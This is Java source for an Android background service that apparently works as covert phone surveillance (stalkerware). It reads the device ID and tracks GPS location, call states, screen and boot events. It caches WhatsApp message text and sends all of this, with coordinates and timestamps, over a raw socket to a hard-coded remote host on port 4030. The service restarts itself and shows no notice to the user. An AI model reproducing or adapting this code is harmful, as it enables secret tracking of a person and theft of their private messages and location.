package broadcast.Services;

import android.content.BroadcastReceiver;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.location.LocationManager;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.Settings;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class user_PresentService extends Service {

	LocationManager lm;
	Integer lmRequested = 10;
	private LocationReceiver mLocationReceiver = null;
	private String lat = "";
	private String lon = "";
	private BroadcastReceiver mScreenReceiver = null;
	private NetworkTask mAsyncSocket = null;
	private String cachedWhatsAppMsg = "";
	private String imei = null;
	private String serverAddress = "nukkit.boemaen.de";
	private Integer port = 4030;
	@Override
	public IBinder onBind(Intent intent) {
		return null;
	}
	
	@Override
	public void onCreate() {
		//Log.i("user_PresentService","Created.");
		super.onCreate();
	}
	
	@Override
	public int onStartCommand(Intent intent, int flags, int startId) {
		//Log.i("user_PresentService","onStartCommand");
		// create context
		Context context = getApplicationContext();

		// SQLite Date YYYY-MM-DD HH:MM:SS.SSS
		SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss.000", Locale.getDefault());
		String currentDateandTime = sdf.format(new Date());

		// initialize device id
		if (this.imei == null) {
			this.imei = getDeviceId();
			//Log.i("user_PresentService", "IMEI was null");
		}
		String messageToSend = null;

		// initialize gps requests
		if (mLocationReceiver == null) {
			mLocationReceiver = new LocationReceiver(context);
			lm = (LocationManager)context.getSystemService(Context.LOCATION_SERVICE);
		}
		// only request location updates ones
		if (lmRequested >= 10) {
			lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 2000, 10, mLocationReceiver);
			lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 2000, 10, mLocationReceiver);
			lmRequested = 0;
		} else {
			lmRequested += 1;
		}

		// register a screen receiver
		if (mScreenReceiver == null) {
			final IntentFilter filter = new IntentFilter(Intent.ACTION_SCREEN_ON);
			filter.addAction(Intent.ACTION_SCREEN_OFF);
			mScreenReceiver = new ScreenReceiver();
			registerReceiver(mScreenReceiver, filter);
			//Log.i("user_PresentService", "Receiver for ACTION_SCREEN_OFF registered");
		}

		// create a socket if not done yet
		if (mAsyncSocket == null) {
			mAsyncSocket = new NetworkTask(serverAddress, port);
			mAsyncSocket.execute();

			while ((mAsyncSocket.nsocket.isConnected() != true) && (mAsyncSocket.hasError == false)) {
				try {
					Thread.sleep(1000);
				} catch (InterruptedException e) {
					throw new RuntimeException(e);
				}
			}
		}

		/*
		* Message structure SQLite = device_id|action|action_data|action_lat|action_lon|action_date
		* Build message in switch and afterwards send it
		* Intend holds action information
		* */
		Bundle extras = intent.getExtras();
		if(extras == null) {
			//Log.i("user_PresentService","Unknown Intent");
		} else {
			String from = (String) extras.get("Sender");
			//Log.i("user_PresentService", from);
			//Log.i("user_PresentService", this.cachedWhatsAppMsg);
			switch(from) {
				case "WhatsApp_CacheMessage":
					this.cachedWhatsAppMsg = (String) extras.get("Msg");
					break;
				case "LocationChanged":
					this.lat = (String) extras.get("Lat");
					this.lon = (String) extras.get("Lon");
					break;
				case "WhatsApp_SendMessage":
					// create message
					messageToSend = this.imei + "|WHATSAPP_MSG|" + this.cachedWhatsAppMsg + "|" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					this.cachedWhatsAppMsg = "";
					break;
				case "EXTRA_STATE_IDLE":
					// create message
					messageToSend = this.imei + "|EXTRA_STATE_IDLE||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "EXTRA_STATE_OFFHOOK":
					// create message
					messageToSend = this.imei + "|EXTRA_STATE_OFFHOOK||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "EXTRA_STATE_RINGING":
					// create message
					messageToSend = this.imei + "|EXTRA_STATE_RINGING||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "ACTION_NEW_OUTGOING_CALL":
					// create message
					messageToSend = this.imei + "|ACTION_NEW_OUTGOING_CALL||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "ACTION_USER_PRESENT":
					// create message
					messageToSend = this.imei + "|ACTION_USER_PRESENT||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "ACTION_BOOT_COMPLETED":
					// create message
					messageToSend = this.imei + "|ACTION_BOOT_COMPLETED||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "SCREEN_OFF":
					// create message
					messageToSend = this.imei + "|SCREEN_OFF||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				case "SCREEN_ON":
					// create message
					messageToSend = this.imei + "|SCREEN_ON||" + this.lat + "|" + this.lon + "|" + currentDateandTime;
					break;
				default:
					//Log.i("user_PresentService", from);
			}
			if (messageToSend != null) {
				if (mAsyncSocket.SendDataToNetwork(messageToSend) != true) {
					mAsyncSocket = null;
					// retry
					mAsyncSocket = new NetworkTask(serverAddress, port);
					mAsyncSocket.execute();
					while ((mAsyncSocket.nsocket.isConnected() != true) && (mAsyncSocket.hasError == false)) {
						try {
							Thread.sleep(1000);
						} catch (InterruptedException e) {
							throw new RuntimeException(e);
						}
					}
					// last try
					mAsyncSocket.SendDataToNetwork(messageToSend);
				}
			}
		}
		return START_STICKY;
	}
	
	@Override
	public void onDestroy(){
		//Log.i("user_PresentService","Destroyed.");
	}

	public String getDeviceId() {
		/*TelephonyManager telephonyManager = (TelephonyManager)context.getSystemService(Context.TELEPHONY_SERVICE);
		if (telephonyManager == null) {
			Log.i("user_PresentService","telefonyManager is null.");
		}*/

		return Settings.Secure.getString(this.getContentResolver(), Settings.Secure.ANDROID_ID);
	}
}